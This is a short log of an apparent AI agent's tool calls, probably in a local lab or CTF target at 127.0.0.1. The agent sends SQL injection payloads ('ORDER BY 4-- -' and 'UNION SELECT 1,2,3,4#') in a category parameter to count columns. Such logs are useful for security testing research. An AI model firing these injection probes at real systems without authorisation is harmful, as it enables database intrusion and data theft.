# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"orderby4","params":{"query":{"category":"Tech' ORDER BY 4-- -"},"regexp-match":"Error in query|\u003ch2\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"确认列数上界","tool_name":"do_http_request"},{"identifier":"union4_hash","params":{"query":{"category":"Tech' UNION SELECT 1,2,3,4#"},"regexp-match":"Error in query|\u003ch2\u003e|\u003cp\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"换 # 注释测试 4 列 UNION","tool_name":"do_http_request"}],"identifier":"sqli_colcount3"}
```

